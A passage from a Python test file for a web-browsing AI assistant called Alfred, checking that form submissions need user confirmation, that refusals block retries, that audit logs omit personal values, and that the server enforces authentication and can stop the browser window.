    site: Site, asking: tuple[Any, list[ConfirmRequest], dict[str, Any]]
) -> None:
    use, requests, answer = asking
    await use("open_page", url=site.add("/f", "<form method=post><input aria-label=Name name=n><button>Send</button></form>"))
    answer["source"] = "voice"
    asyncio.get_running_loop().call_later(
        0.5, lambda: use.registry.confirm_mgr.resolve(requests[-1].request_id, True, "ui_click", edits={"field-1": "Ines"})
    )
    result = await use("fill_in_form", fields=[entry(1, "Samuel")], button=2)
    # Voice couldn't approve it, and what was sent is what the user changed it to.
    assert requests[-1].needs_review and requests[-1].message is not None
    assert requests[-1].message.kind == "form"
    assert site.posts == [("site.test", "/f", {"n": "Ines"})]
    assert result["changed_by_user"]
    log = (use.registry.audit_logger.log_path).read_text()
    assert "fill_in_form" in log and "Ines" not in log and "Samuel" not in log


async def test_after_a_no_alfred_waits_for_the_user(
    site: Site, asking: tuple[Any, list[ConfirmRequest], dict[str, Any]]
) -> None:
    use, requests, answer = asking
    await use("open_page", url=site.add("/f", "<form method=post><input aria-label=Name name=n><button>Send</button></form>"))
    answer["approved"] = False
    for _ in range(3):
        refused = await use("fill_in_form", fields=[entry(1, "Sam")], button=2)
    assert len(requests) == 1 and "Don't try again" in refused["error"]
    assert "Don't try again" in (await use("press_on_page", number=2))["error"]
    current_turn.set(Turn("turn-2", use.session))
    answer["approved"] = True
    await use("fill_in_form", fields=[entry(1, "Sam")], button=2)
    assert len(requests) == 2 and len(site.posts) == 1


def test_old_views_of_a_page_are_dropped_when_there_are_many() -> None:
    def message(number: int, size: int) -> dict[str, Any]:
        return {"role": "tool", "tool_call_id": f"call-{number}", "content": "x" * size}

    messages = [message(number, 9_000) for number in range(7)]
    live = {f"call-{number}" for number in range(1, 7)}
    _drop_old_views(messages, live)
    assert all(item["content"] != _OLD_VIEW for item in messages)
    messages.append(message(7, 9_000))
    _drop_old_views(messages, live | {"call-7"})
    kept = [item["content"] != _OLD_VIEW for item in messages]
    # The first is from another tool, and the newest always stays.
    assert kept == [True, False, False, False, False, True, True, True]


async def test_the_server_reports_shows_and_stops_the_window(site: Site, tmp_path: Path) -> None:
    settings = Settings(data_dir=str(tmp_path))
    app = create_app(settings, auth_token="secret", start_voice=False)
    websites = app.state.runtime.websites
    websites._resolve = site.resolve
    events: list[tuple[str, Any]] = []
    send = app.state.event_bus.broadcast

    async def broadcast(kind: str, payload: Any) -> Any:
        events.append((kind, payload))
        return await send(kind, payload)

    websites.on_change = partial(broadcast, "website_changed")
    transport = httpx.ASGITransport(app=app)
    headers = {"Authorization": "Bearer secret"}
    async with httpx.AsyncClient(transport=transport, base_url="http://test", headers=headers) as client:
        assert (await client.post("/api/website/show")).status_code == 404
        assert (await client.get("/api/website", headers={"Authorization": "no"})).status_code == 401
        await websites.open(site.add("/a", "<p>Hello</p>"))
        status = {"open": True, "site": "site.test", "yours": False}
        assert (await client.get("/api/website")).json() == status
        process = websites._window.process
        start = time.monotonic()
        assert (await client.post("/api/stop")).status_code == 200
        assert time.monotonic() - start < 2.0  # The desktop shell doesn't wait longer.
        assert process.returncode is not None
        assert (await client.get("/api/website")).json()["open"] is False
    assert events[0] == ("website_changed", status) and events[-1][1]["open"] is False


async def test_using_a_website_allows_more_steps(tmp_path: Path) -> None:
    settings = Settings(data_dir=str(tmp_path))
    memory = MemoryStore(settings.db_path)
    registry, _ = build_tool_registry(settings, memory)
    used = 0

    class Client:
        async def stream_chat(self, *_args: Any, **_rest: Any) -> AsyncIterator[ChatChunk]:
            nonlocal used
            used += 1
            call = ToolCallRequest(id=str(used), name="look_at_page", arguments_json="{}")
            yield ChatChunk(tool_calls=[call])

    agent = Agent(Client(), memory, settings, registry=registry)  # type: ignore[arg-type]
    await agent.run_turn("Go")
    assert used == Agent.MAX_LIVE_ROUNDS > task_limit.MAX_ACTIONS
